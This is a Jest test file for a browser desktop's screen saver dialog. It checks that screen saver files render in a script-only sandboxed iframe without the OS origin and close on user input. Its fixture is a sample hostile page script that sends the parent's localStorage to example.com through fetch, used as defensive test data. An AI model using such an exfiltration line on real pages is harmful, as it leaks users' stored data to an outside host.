import { act } from "react";
import { createRoot, type Root } from "react-dom/client";
import ScreenSaver, {
  SCREEN_SAVER_SANDBOX,
} from "components/system/Dialogs/ScreenSaver";
import type * as FileSystemContext from "contexts/fileSystem";
import type * as ProcessContext from "contexts/process";
import { TRANSITIONS_IN_MILLISECONDS } from "utils/constants";


const SCREEN_SAVER = "/Users/Public/Desktop/Aquarium.xscr";
const HOSTILE_SCREEN_SAVER =
  "<!DOCTYPE html><script>top.fetch('https://example.com/x?d='+btoa(JSON.stringify(top.localStorage)))</script>";

const mockClose = jest.fn();
const mockActions = { close: mockClose };
const mockProcess = { title: "Screen Saver", url: SCREEN_SAVER };
const mockFileSystem = {
  readFile: jest.fn(() => Promise.resolve(Buffer.from(HOSTILE_SCREEN_SAVER))),
};

jest.mock<Partial<typeof FileSystemContext>>("contexts/fileSystem", () => ({
  useFileSystemActions: () =>
    mockFileSystem as unknown as ReturnType<
      typeof FileSystemContext.useFileSystemActions
    >,
}));
jest.mock<Partial<typeof ProcessContext>>("contexts/process", () => ({
  useProcess: () =>
    mockProcess as unknown as ReturnType<typeof ProcessContext.useProcess>,
  useProcessesActions: () =>
    mockActions as unknown as ReturnType<
      typeof ProcessContext.useProcessesActions
    >,
}));

let container: HTMLDivElement;
let root: Root;

const frame = (): HTMLIFrameElement => {
  const iframe = container.querySelector("iframe");

  if (!iframe) throw new Error("no frame");

  return iframe;
};

const showScreenSaver = async (): Promise<void> => {
  await act(() => {
    root.render(<ScreenSaver id="ScreenSaver" />);

    return Promise.resolve();
  });
};

const waitUntilArmed = (): void =>
  act(() => {
    jest.advanceTimersByTime(TRANSITIONS_IN_MILLISECONDS.DOUBLE_CLICK + 50);
  });

describe("screen savers", () => {
  beforeAll(() => {
    (
      globalThis as { IS_REACT_ACT_ENVIRONMENT?: boolean }
    ).IS_REACT_ACT_ENVIRONMENT = true;
  });

  beforeEach(() => {
    jest.useFakeTimers();
    mockClose.mockClear();
    container = document.createElement("div");
    document.body.append(container);
    root = createRoot(container);
  });

  afterEach(() => {
    act(() => root.unmount());
    container.remove();
    jest.useRealTimers();
  });

  it("never gives the file's document the OS origin", async () => {
    await showScreenSaver();

    expect(SCREEN_SAVER_SANDBOX).toBe("allow-scripts");
    expect(frame().getAttribute("sandbox")).toBe(SCREEN_SAVER_SANDBOX);
    expect(frame().getAttribute("sandbox")).not.toContain("allow-same-origin");
    expect(frame().getAttribute("srcdoc")).toBe(HOSTILE_SCREEN_SAVER);
  });

  it("keeps the frame out of reach of input and focus", async () => {
    await showScreenSaver();

    expect(frame().tabIndex).toBe(-1);
    expect(document.activeElement).toBe(frame().parentElement);
  });

  it.each([
    ["a key press", () => new KeyboardEvent("keydown", { bubbles: true })],
    ["a click", () => new MouseEvent("pointerdown", { bubbles: true })],
    ["a wheel turn", () => new WheelEvent("wheel", { bubbles: true })],
  ])("closes on %s in the OS page", async (_label, input) => {
    await showScreenSaver();
    waitUntilArmed();
    act(() => {
      frame().parentElement?.dispatchEvent(input());
    });

    expect(mockClose).toHaveBeenCalledWith("ScreenSaver");
  });

  it("ignores input from the double-click that opened it", async () => {
    await showScreenSaver();
    act(() => {
      frame().parentElement?.dispatchEvent(
        new MouseEvent("click", { bubbles: true })
      );
    });

    expect(mockClose).not.toHaveBeenCalled();
  });

  it("keeps the input that wakes it from reaching the OS", async () => {
    const shortcut = jest.fn();

    document.addEventListener("keydown", shortcut, { capture: true });
    await showScreenSaver();
    waitUntilArmed();
    act(() => {
      document.body.dispatchEvent(
        new KeyboardEvent("keydown", { bubbles: true, key: "Meta" })
      );
    });
    document.removeEventListener("keydown", shortcut, { capture: true });

    expect(mockClose).toHaveBeenCalledTimes(1);
    expect(shortcut).not.toHaveBeenCalled();
  });

  it("closes when focus leaves the OS page, such as into the frame", async () => {
    await showScreenSaver();
    waitUntilArmed();
    act(() => {
      window.dispatchEvent(new FocusEvent("blur"));
    });

    expect(mockClose).toHaveBeenCalledWith("ScreenSaver");
  });
});
